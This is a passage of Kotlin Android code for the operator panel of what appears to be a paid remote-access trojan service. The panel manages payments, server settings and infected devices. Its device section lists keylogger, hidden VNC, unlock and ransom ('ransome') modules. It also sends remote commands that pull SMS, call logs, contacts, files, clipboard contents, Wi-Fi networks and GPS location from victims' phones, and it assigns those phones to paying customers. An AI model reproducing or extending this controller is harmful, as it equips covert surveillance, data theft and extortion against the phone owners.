        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(10).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        val bg = when (type) {
            "ERROR" -> pal.disabledBg
            "WARNING", "WARN" -> pal.badgeBg
            else -> pal.enabledBg
        }
        val fg = when (type) {
            "ERROR" -> pal.disabledText
            "WARNING", "WARN" -> pal.badgeText
            else -> pal.enabledText
        }
        val head = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        head.addView(badge(type, bg, fg))
        head.addView(
            textView("  $category · ${formatDateTime(createdAt)}", 11f, pal.textSecondary),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        box.addView(head)
        box.addView(textView(message, 12f, pal.textPrimary))
        if (details.isNotEmpty() && details != "null") {
            box.addView(textView(details.take(300), 11f, pal.textSecondary))
        }
        return box
    }

    private fun confirmClearLogs() {
        AlertDialog.Builder(this)
            .setTitle("Очистить логи?")
            .setMessage("Все записи журнала будут удалены.")
            .setPositiveButton("Очистить") { _, _ ->
                runAdminAction({ loadLogs() }) { FasonAccount.clearLogs(this) }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    // ---- Admin: payments ----

    private fun loadPayments() {
        paymentsContainer.removeAllViews()
        paymentsContainer.addView(textView("Загрузка платежей...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                paymentsData = withContext(Dispatchers.IO) {
                    FasonAccount.fetchPaymentRequests(this@AccountActivity, paymentsStatus, null)
                }
                renderPayments()
            } catch (e: Throwable) {
                renderAdminError(paymentsContainer, "Платежи", e.message ?: "неизвестная ошибка") { loadPayments() }
            }
        }
    }

    private fun renderPayments() {
        val data = paymentsData ?: return
        paymentsContainer.removeAllViews()
        val requests = data.optJSONArray("requests") ?: JSONArray()
        val counts = data.optJSONObject("counts") ?: JSONObject()

        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Платежи (${requests.length()})", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        header.addView(smallButton("Обновить") { loadPayments() })
        paymentsContainer.addView(header)
        paymentsContainer.addView(
            textView(
                "Ожидают: ${counts.optInt("pending")} · Одобрены: ${counts.optInt("approved")} · Отклонены: ${counts.optInt("rejected")}",
                12f,
                pal.textSecondary
            )
        )

        val filterRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
        }
        val filters = listOf("" to "Все", "pending" to "Ожидают", "approved" to "Одобрены", "rejected" to "Отклонены")
        for ((index, pair) in filters.withIndex()) {
            val active = (paymentsStatus ?: "") == pair.first
            filterRow.addView(
                actionButton(pair.second) {
                    paymentsStatus = if (pair.first.isEmpty()) null else pair.first
                    loadPayments()
                }.apply {
                    if (active) backgroundTintList = ColorStateList.valueOf(pal.accent)
                    if (active) setTextColor(pal.onAccent)
                },
                actionParams(index < filters.size - 1)
            )
        }
        paymentsContainer.addView(filterRow)

        if (requests.length() == 0) {
            paymentsContainer.addView(textView("Заявок нет", 12f, pal.textSecondary).apply { setPadding(0, dp(8), 0, 0) })
        } else {
            for (i in 0 until requests.length()) {
                val request = requests.optJSONObject(i) ?: continue
                paymentsContainer.addView(paymentCard(request))
            }
        }
    }

    private fun paymentCard(request: JSONObject): View {
        val id = request.optLong("id")
        val status = request.optString("status", "pending")
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        val titleRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        titleRow.addView(
            textView(
                "${request.optString("username").ifEmpty { request.optString("userId") }} · ${request.optString("amount")} ${request.optString("currency")}",
                14f,
                pal.textPrimary,
                bold = true
            ),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        val (bg, fg) = when (status) {
            "approved" -> pal.enabledBg to pal.enabledText
            "rejected" -> pal.disabledBg to pal.disabledText
            else -> pal.badgeBg to pal.badgeText
        }
        titleRow.addView(badge(status, bg, fg))
        box.addView(titleRow)
        box.addView(
            textView(
                "${request.optString("methodName")} · ${request.optString("network")} · ${request.optInt("periodDays")} дн.",
                11f,
                pal.textSecondary
            )
        )
        val packageName = request.optString("packageName")
        if (packageName.isNotEmpty()) box.addView(textView("Пакет: $packageName", 11f, pal.textSecondary))
        box.addView(textView("TXID: ${request.optString("txid")}", 11f, pal.textSecondary))
        box.addView(textView("Создана: ${formatDateTime(request.optString("createdAt"))}", 11f, pal.textSecondary))
        val note = request.optString("adminNote")
        if (note.isNotEmpty()) box.addView(textView("Комментарий: $note", 11f, pal.textSecondary))
        val reason = request.optString("rejectReason")
        if (reason.isNotEmpty()) box.addView(textView("Причина отказа: $reason", 11f, pal.textSecondary))
        if (request.optBoolean("hasScreenshot", false)) {
            box.addView(textView("Есть скриншот оплаты", 11f, pal.textSecondary))
        }
        if (status == "pending") {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                setPadding(0, dp(10), 0, 0)
            }
            row.addView(actionButton("Одобрить") { confirmApprovePayment(request) }, actionParams(true))
            row.addView(actionButton("Отклонить") { showRejectPaymentDialog(request) }, actionParams(true))
            row.addView(View(this), actionParams(false))
            box.addView(row)
        }
        return box
    }

    private fun confirmApprovePayment(request: JSONObject) {
        val input = EditText(this).apply {
            hint = "Комментарий администратора (необязательно)"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("Одобрить платёж #${request.optLong("id")}?")
            .setView(box)
            .setPositiveButton("Одобрить") { _, _ ->
                val note = input.text.toString().trim()
                runAdminAction({ loadPayments() }) {
                    FasonAccount.approvePaymentRequest(this, request.optLong("id"), note.ifEmpty { null })
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showRejectPaymentDialog(request: JSONObject) {
        val input = EditText(this).apply {
            hint = "Причина отказа"
            setSingleLine(true)
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("Отклонить платёж #${request.optLong("id")}")
            .setView(box)
            .setPositiveButton("Отклонить") { _, _ ->
                val reason = input.text.toString().trim()
                if (reason.isEmpty()) {
                    Toast.makeText(this, "Укажите причину отказа", Toast.LENGTH_SHORT).show()
                } else {
                    runAdminAction({ loadPayments() }) {
                        FasonAccount.rejectPaymentRequest(this, request.optLong("id"), reason)
                    }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    // ---- Admin: settings ----

    private fun loadSettings() {
        settingsContainer.removeAllViews()
        settingsContainer.addView(textView("Загрузка настроек...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                val config = withContext(Dispatchers.IO) { FasonAccount.fetchConfig(this@AccountActivity) }
                renderSettings(config)
            } catch (e: Throwable) {
                renderAdminError(settingsContainer, "Настройки", e.message ?: "неизвестная ошибка") { loadSettings() }
            }
        }
    }

    private fun renderSettings(config: JSONObject) {
        settingsContainer.removeAllViews()
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Настройки сервера", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        header.addView(smallButton("Обновить") { loadSettings() })
        settingsContainer.addView(header)
        settingsContainer.addView(textView("Конфигурация сервера gup.goloai.ru", 12f, pal.textSecondary))

        val editable = mapOf(
            "logger.console.enabled" to "Консольный логгер",
            "build.showServerUrl" to "Показывать URL сервера при сборке",
            "security.allowRegistration" to "Разрешить регистрацию"
        )
        if (FasonAccount.hasPermission(this, "settings:edit")) {
            for ((key, label) in editable) {
                val value = valueByPath(config, key)
                if (value == null) continue
                val row = LinearLayout(this).apply {
                    orientation = LinearLayout.HORIZONTAL
                    gravity = Gravity.CENTER_VERTICAL
                    layoutParams = LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT
                    ).apply { topMargin = dp(8) }
                }
                row.addView(
                    textView("$label: $value", 12f, pal.textPrimary),
                    LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                )
                val next = if (value == "true") "false" else "true"
                row.addView(actionButton("→ $next") {
                    runAdminAction({ loadSettings() }) { FasonAccount.setConfig(this, key, next) }
                })
                settingsContainer.addView(row)
            }
        }

        val flat = ArrayList<Pair<String, String>>()
        flattenConfig(config, "", flat)
        for ((key, value) in flat) {
            val box = LinearLayout(this).apply {
                orientation = LinearLayout.VERTICAL
                setPadding(dp(10), dp(6), dp(10), dp(6))
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(6) }
                background = GradientDrawable().apply {
                    shape = GradientDrawable.RECTANGLE
                    cornerRadius = dp(10).toFloat()
                    setColor(pal.chipBg)
                    setStroke(dp(1), pal.cardStroke)
                }
            }
            box.addView(textView(key, 11f, pal.textSecondary))
            box.addView(textView(value.take(300), 12f, pal.textPrimary))
            settingsContainer.addView(box)
        }
    }

    private fun valueByPath(obj: JSONObject, path: String): String? {
        var current: Any? = obj
        for (part in path.split('.')) {
            val json = current as? JSONObject ?: return null
            if (!json.has(part)) return null
            current = json.opt(part)
        }
        return current?.toString()
    }

    private fun flattenConfig(obj: JSONObject, prefix: String, out: ArrayList<Pair<String, String>>) {
        val keys = obj.keys()
        while (keys.hasNext()) {
            val key = keys.next()
            val value = obj.opt(key)
            val path = if (prefix.isEmpty()) key else "$prefix.$key"
            if (value is JSONObject) {
                flattenConfig(value, path, out)
            } else {
                out.add(path to value.toString())
            }
        }
    }

    private fun addGridTo(container: LinearLayout, tiles: List<Triple<String, String, String?>>) {
        for (i in tiles.indices step 2) {
            val row = LinearLayout(this).apply {
                orientation = LinearLayout.HORIZONTAL
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = dp(8) }
            }
            row.addView(
                statTile(tiles[i]),
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(8) }
            )
            if (i + 1 < tiles.size) {
                row.addView(statTile(tiles[i + 1]), LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
            } else {
                row.addView(View(this), LinearLayout.LayoutParams(0, 1, 1f))
            }
            container.addView(row)
        }
    }

    // ---- Admin: devices ----

    private val devicePagePermissions = mapOf(
        "info" to "device:view",
        "sms" to "device:sms",
        "calls" to "device:calls",
        "contacts" to "device:contacts",
        "gps" to "device:gps",
        "camera" to "device:camera",
        "mic" to "device:mic",
        "files" to "device:files",
        "wifi" to "device:wifi",
        "clipboard" to "device:clipboard",
        "notifications" to "device:notifications",
        "permissions" to "device:permissions",
        "apps" to "device:apps",
        "visibility" to "device:visibility",
        "hvnc" to "device:hvnc",
        "keylogger" to "device:keylogger",
        "unlock" to "device:unlock",
        "ransome" to "device:ransome",
        "downloads" to "files:download"
    )

    private fun loadDevices() {
        devicesContainer.removeAllViews()
        devicesContainer.addView(textView("Загрузка устройств...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                devicesData = withContext(Dispatchers.IO) { FasonAccount.fetchDevices(this@AccountActivity) }
                renderDevices()
            } catch (e: Throwable) {
                renderAdminError(devicesContainer, "Устройства", e.message ?: "неизвестная ошибка") { loadDevices() }
            }
        }
    }

    private fun renderDevices() {
        val data = devicesData ?: return
        val clients = data.optJSONArray("clients") ?: JSONArray()
        devicesContainer.removeAllViews()
        val header = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        header.addView(
            textView("Устройства (${data.optInt("total")})", 17f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        header.addView(smallButton("Обновить") { loadDevices() })
        devicesContainer.addView(header)
        devicesContainer.addView(
            textView("Онлайн: ${data.optInt("online")} · Оффлайн: ${data.optInt("offline")}", 12f, pal.textSecondary)
        )
        if (clients.length() == 0) {
            devicesContainer.addView(textView("Устройств нет", 12f, pal.textSecondary).apply { setPadding(0, dp(8), 0, 0) })
            return
        }
        for (i in 0 until clients.length()) {
            val client = clients.optJSONObject(i) ?: continue
            devicesContainer.addView(deviceCard(client))
        }
    }

    private fun deviceCard(client: JSONObject): View {
        val id = client.optString("id")
        val online = client.optBoolean("online", false)
        val expanded = expandedDevices.contains(id)

        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(12), dp(12), dp(12), dp(12))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(8) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(14).toFloat()
                setColor(pal.chipBg)
                setStroke(dp(1), pal.cardStroke)
            }
        }

        val titleRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        val model = listOf(
            client.optString("deviceBrand"),
            client.optString("deviceModel")
        ).filter { it.isNotEmpty() }.joinToString(" ")
        titleRow.addView(
            textView(model.ifEmpty { "Устройство $id" }, 14f, pal.textPrimary, bold = true),
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        titleRow.addView(
            badge(
                if (online) "Онлайн" else "Оффлайн",
                if (online) pal.enabledBg else pal.disabledBg,
                if (online) pal.enabledText else pal.disabledText
            )
        )
        box.addView(titleRow)
        box.addView(textView("ID: $id", 11f, pal.textSecondary))
        val version = client.optString("deviceVersion")
        if (version.isNotEmpty()) box.addView(textView("Android: $version", 11f, pal.textSecondary))
        val place = listOf(client.optString("ip"), client.optString("city"), client.optString("country"))
            .filter { it.isNotEmpty() }.joinToString(" · ")
        if (place.isNotEmpty()) box.addView(textView(place, 11f, pal.textSecondary))
        box.addView(textView("Последняя активность: ${formatDateTime(client.optString("lastSeen"))}", 11f, pal.textSecondary))
        val owner = client.optString("ownerId")
        box.addView(textView("Владелец: ${owner.ifEmpty { "не назначен" }}", 11f, pal.textSecondary))
        box.addView(textView("GPS-интервал: ${client.optInt("gpsInterval")} с", 11f, pal.textSecondary))
        val path = client.optString("currentPath")
        if (path.isNotEmpty()) box.addView(textView("Путь: $path", 11f, pal.textSecondary))

        val row1 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(10), 0, 0)
        }
        row1.addView(
            actionButton(if (expanded) "Свернуть" else "Данные") {
                if (expanded) {
                    expandedDevices.remove(id)
                } else {
                    expandedDevices.add(id)
                    if (deviceSelectedPage[id] == null) deviceSelectedPage[id] = "info"
                }
                renderDevices()
                if (!expanded && devicePageData["$id:${deviceSelectedPage[id]}"] == null) {
                    loadDevicePage(id, deviceSelectedPage[id] ?: "info")
                }
            },
            actionParams(true)
        )
        if (FasonAccount.hasPermission(this, "device:command")) {
            row1.addView(actionButton("Команды") { showDeviceCommandsDialog(client) }, actionParams(true))
        }
        if (FasonAccount.hasPermission(this, "device:gps")) {
            row1.addView(actionButton("GPS") { showGpsIntervalDialog(client) }, actionParams(false))
        }

        val row2 = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(6), 0, 0)
        }
        if (FasonAccount.hasPermission(this, "users:manage")) {
            row2.addView(
                actionButton(if (owner.isEmpty()) "Назначить" else "Открепить") {
                    if (owner.isEmpty()) showAssignDeviceDialog(client) else {
                        runAdminAction({ loadDevices() }) { FasonAccount.unassignDevice(this, id) }
                    }
                },
                actionParams(true)
            )
        }
        if (FasonAccount.hasPermission(this, "device:delete")) {
            row2.addView(actionButton("Удалить") { confirmDeleteDevice(client) }, actionParams(true))
        }
        row2.addView(View(this), actionParams(false))

        box.addView(row1)
        box.addView(row2)

        if (expanded) {
            box.addView(devicePagesSection(client))
        }
        return box
    }

    private fun devicePagesSection(client: JSONObject): View {
        val id = client.optString("id")
        val section = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(0, dp(10), 0, 0)
        }
        val selected = deviceSelectedPage[id] ?: "info"
        val pages = devicePagePermissions.filterValues { FasonAccount.hasPermission(this, it) }.keys.toList()

        val chips = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        var row: LinearLayout? = null
        for ((index, page) in pages.withIndex()) {
            if (index % 3 == 0) {
                val newRow = LinearLayout(this).apply {
                    orientation = LinearLayout.HORIZONTAL
                    layoutParams = LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT,
                        ViewGroup.LayoutParams.WRAP_CONTENT
                    ).apply { topMargin = dp(4) }
                }
                chips.addView(newRow)
                row = newRow
            }
            val active = page == selected
            row?.addView(
                actionButton(page) {
                    deviceSelectedPage[id] = page
                    renderDevices()
                    loadDevicePage(id, page)
                }.apply {
                    if (active) backgroundTintList = ColorStateList.valueOf(pal.accent)
                    if (active) setTextColor(pal.onAccent)
                },
                LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f).apply { marginEnd = dp(4) }
            )
        }
        section.addView(chips)

        val key = "$id:$selected"
        val error = devicePageErrors[key]
        if (error != null) {
            section.addView(textView("Ошибка: $error", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        } else if (!devicePageData.containsKey(key)) {
            section.addView(textView("Загрузка...", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
        } else {
            renderDevicePageData(section, devicePageData[key])
        }

        val actions = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            setPadding(0, dp(8), 0, 0)
        }
        if (FasonAccount.hasPermission(this, "device:command")) {
            actions.addView(
                actionButton("Стоп стримов") {
                    runAdminAction({ loadDevicePage(id, selected) }) { FasonAccount.stopDeviceStreams(this, id) }
                },
                actionParams(true)
            )
        }
        if (FasonAccount.hasPermission(this, "device:delete")) {
            actions.addView(
                actionButton("Очистить $selected") {
                    confirmClearDevicePage(client, selected)
                },
                actionParams(true)
            )
        }
        actions.addView(View(this), actionParams(false))
        section.addView(actions)
        return section
    }

    private fun loadDevicePage(id: String, page: String) {
        val key = "$id:$page"
        devicePageErrors.remove(key)
        lifecycleScope.launch {
            try {
                val data = withContext(Dispatchers.IO) { FasonAccount.fetchDevicePage(this@AccountActivity, id, page) }
                devicePageData[key] = data
            } catch (e: Throwable) {
                devicePageErrors[key] = e.message ?: "неизвестная ошибка"
            }
            renderDevices()
        }
    }

    private fun renderDevicePageData(container: LinearLayout, data: Any?) {
        when (data) {
            null -> container.addView(textView("Нет данных", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
            is JSONArray -> {
                if (data.length() == 0) {
                    container.addView(textView("Список пуст", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
                } else {
                    for (i in 0 until data.length()) {
                        container.addView(jsonRow(data.opt(i)))
                    }
                }
            }
            is JSONObject -> {
                val list = data.optJSONArray("list")
                if (list != null) {
                    val extra = ArrayList<Pair<String, String>>()
                    val keys = data.keys()
                    while (keys.hasNext()) {
                        val k = keys.next()
                        if (k == "list") continue
                        val v = data.opt(k)
                        if (v != null && v != JSONObject.NULL) extra.add(k to v.toString())
                    }
                    if (extra.isNotEmpty()) {
                        container.addView(
                            textView(extra.joinToString(" · ") { "${it.first}: ${it.second}" }, 11f, pal.textSecondary)
                                .apply { setPadding(0, dp(6), 0, 0) }
                        )
                    }
                    if (list.length() == 0) {
                        container.addView(textView("Список пуст", 12f, pal.textSecondary).apply { setPadding(0, dp(6), 0, 0) })
                    } else {
                        for (i in 0 until list.length()) {
                            container.addView(jsonRow(list.opt(i)))
                        }
                    }
                } else {
                    container.addView(jsonRow(data))
                }
            }
            else -> container.addView(textView(data.toString(), 12f, pal.textPrimary))
        }
    }

    private fun jsonRow(value: Any?): View {
        val box = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(10), dp(8), dp(10), dp(8))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = dp(6) }
            background = GradientDrawable().apply {
                shape = GradientDrawable.RECTANGLE
                cornerRadius = dp(10).toFloat()
                setColor(pal.card)
                setStroke(dp(1), pal.cardStroke)
            }
        }
        if (value is JSONObject) {
            val keys = value.keys()
            var added = 0
            while (keys.hasNext() && added < 30) {
                val k = keys.next()
                val v = value.opt(k)
                if (v == null || v == JSONObject.NULL) continue
                val text = when (v) {
                    is JSONObject, is JSONArray -> v.toString()
                    else -> v.toString()
                }
                if (text.isEmpty()) continue
                box.addView(textView("$k: ${text.take(300)}", 12f, pal.textPrimary))
                added++
            }
            if (added == 0) box.addView(textView("(пусто)", 12f, pal.textSecondary))
        } else {
            box.addView(textView(value?.toString()?.take(500) ?: "—", 12f, pal.textPrimary))
        }
        return box
    }

    private fun showDeviceCommandsDialog(client: JSONObject) {
        val id = client.optString("id")
        val presets = ArrayList<Triple<String, String, String>>()
        presets.add(Triple("device", "info", "Информация об устройстве"))
        if (FasonAccount.hasPermission(this, "device:gps")) presets.add(Triple("location", "get", "Запросить геолокацию"))
        if (FasonAccount.hasPermission(this, "device:apps")) presets.add(Triple("apps", "list", "Список приложений"))
        if (FasonAccount.hasPermission(this, "device:sms")) presets.add(Triple("sms", "list", "Список SMS"))
        if (FasonAccount.hasPermission(this, "device:calls")) presets.add(Triple("calls", "list", "Журнал звонков"))
        if (FasonAccount.hasPermission(this, "device:contacts")) presets.add(Triple("contacts", "list", "Контакты"))
        if (FasonAccount.hasPermission(this, "device:clipboard")) presets.add(Triple("clipboard", "read", "Прочитать буфер обмена"))
        if (FasonAccount.hasPermission(this, "device:camera")) presets.add(Triple("camera", "list", "Список камер"))
        if (FasonAccount.hasPermission(this, "device:files")) presets.add(Triple("files", "list", "Список файлов"))
        if (FasonAccount.hasPermission(this, "device:wifi")) presets.add(Triple("wifi", "list", "Wi-Fi сети"))

        val labels = presets.map { it.third }.toTypedArray()
        AlertDialog.Builder(this)
            .setTitle("Команда устройству")
            .setItems(labels) { _, which ->
                val (type, action, label) = presets[which]
                runAdminAction({
                    if (expandedDevices.contains(id)) loadDevicePage(id, deviceSelectedPage[id] ?: "info")
                }) {
                    val params = when {
                        type == "apps" && action == "list" -> JSONObject().put("system", true)
                        type == "contacts" && action == "list" -> JSONObject().put("limit", 2000)
                        type == "calls" && action == "list" -> JSONObject().put("limit", 500)
                        type == "files" && action == "list" -> JSONObject().put("path", client.optString("currentPath"))
                        else -> JSONObject()
                    }
                    val result = FasonAccount.sendDeviceCommand(this, id, type, action, params)
                    val sent = result.optBoolean("sent")
                    val queued = result.optBoolean("queued")
                    Toast.makeText(
                        this,
                        if (sent) "$label: отправлено" else if (queued) "$label: в очереди" else "$label: отправлено",
                        Toast.LENGTH_SHORT
                    ).show()
                    result
                }
            }
            .setNegativeButton("Закрыть", null)
            .show()
    }

    private fun showGpsIntervalDialog(client: JSONObject) {
        val id = client.optString("id")
        val input = EditText(this).apply {
            hint = "Интервал в секундах (0–3600)"
            setSingleLine(true)
            inputType = InputType.TYPE_CLASS_NUMBER
            setText(client.optInt("gpsInterval").toString())
            setTextColor(pal.textPrimary)
            setHintTextColor(pal.textSecondary)
        }
        val box = LinearLayout(this).apply { setPadding(dp(20), dp(8), dp(20), 0) }
        box.addView(input)
        AlertDialog.Builder(this)
            .setTitle("GPS-интервал")
            .setView(box)
            .setPositiveButton("Сохранить") { _, _ ->
                val interval = input.text.toString().trim().toIntOrNull() ?: 0
                if (interval < 0 || interval > 3600) {
                    Toast.makeText(this, "Допустимо 0–3600 секунд", Toast.LENGTH_SHORT).show()
                } else {
                    runAdminAction({ loadDevices() }) {
                        FasonAccount.setDeviceGpsInterval(this, id, interval)
                    }
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun showAssignDeviceDialog(client: JSONObject) {
        val id = client.optString("id")
        lifecycleScope.launch {
            try {
                val users = withContext(Dispatchers.IO) { FasonAccount.fetchUsers(this@AccountActivity) }
                val candidates = ArrayList<Pair<String, String>>()
                for (i in 0 until users.length()) {
                    val user = users.optJSONObject(i) ?: continue
                    candidates.add(user.optString("id") to user.optString("username"))
                }
                if (candidates.isEmpty()) {
                    Toast.makeText(this@AccountActivity, "Пользователи не найдены", Toast.LENGTH_SHORT).show()
                    return@launch
                }
                val labels = candidates.map { it.second }.toTypedArray()
                AlertDialog.Builder(this@AccountActivity)
                    .setTitle("Назначить устройство")
                    .setItems(labels) { _, which ->
                        val ownerId = candidates[which].first
                        runAdminAction({ loadDevices() }) {
                            FasonAccount.assignDevice(this@AccountActivity, id, ownerId)
                        }
                    }
                    .setNegativeButton("Отмена", null)
                    .show()
            } catch (e: Throwable) {
                Toast.makeText(this@AccountActivity, e.message ?: "Ошибка", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun confirmDeleteDevice(client: JSONObject) {
        val id = client.optString("id")
        AlertDialog.Builder(this)
            .setTitle("Удалить устройство?")
            .setMessage("Устройство $id и все его данные будут удалены.")
            .setPositiveButton("Удалить") { _, _ ->
                runAdminAction({
                    expandedDevices.remove(id)
                    loadDevices()
                }) {
                    FasonAccount.deleteDevice(this, id)
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    private fun confirmClearDevicePage(client: JSONObject, page: String) {
        val id = client.optString("id")
        AlertDialog.Builder(this)
            .setTitle("Очистить данные «$page»?")
            .setMessage("Все сохранённые данные этой страницы будут удалены.")
            .setPositiveButton("Очистить") { _, _ ->
                runAdminAction({ loadDevicePage(id, page) }) {
                    FasonAccount.clearDevicePage(this, id, page)
                }
            }
            .setNegativeButton("Отмена", null)
            .show()
    }

    // ---- UI ----

    private fun createContentView(): ScrollView {
        animateIndex = 0
        val scroll = ScrollView(this).apply { setBackgroundColor(pal.bg) }
        val content = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(16), dp(12), dp(16), dp(28))
            setBackgroundColor(pal.bg)
        }

        content.addView(headerCard())

        content.addView(sectionTitle("СТАТУС"))
        statusText = textView("Статус: не выполнен вход", 14f, pal.textPrimary)
        statusBadge = badge("Не авторизован", pal.disabledBg, pal.disabledText)
        val statusRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
            gravity = Gravity.CENTER_VERTICAL
        }
        statusRow.addView(
            statusText,
            LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        )
        statusRow.addView(statusBadge)
        val statusCard = cardLayout()
        statusCard.addView(statusRow)
        content.addView(statusCard)
        animateIn(statusCard)

        content.addView(sectionTitle("ВХОД"))
        val loginCard = cardLayout()
        usernameField = field("Логин", InputType.TYPE_CLASS_TEXT)
        passwordField = field("Пароль", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD)
        loginButton = primaryButton(VIEW_LOGIN, "Войти") { }
        loginCard.addView(usernameField)
        loginCard.addView(passwordField)
        loginCard.addView(loginButton)
        dashboardContainer = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            visibility = View.GONE
        }
        loginCard.addView(dashboardContainer)
        content.addView(loginCard)
        animateIn(loginCard)

        vpnCard = cardLayout()
        vpnCard.visibility = View.GONE
        vpnContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        vpnCard.addView(vpnContainer)
        content.addView(vpnCard)
        animateIn(vpnCard)

        usersCard = cardLayout()
        usersCard.visibility = View.GONE
        usersContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        usersCard.addView(usersContainer)
        content.addView(usersCard)
        animateIn(usersCard)

        logsCard = cardLayout()
        logsCard.visibility = View.GONE
        logsContainer = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        logsCard.addView(logsContainer)
        content.addView(logsCard)
        animateIn(logsCard)

        paymentsCard = cardLayout()
        paymentsCard.visibility = View.GONE
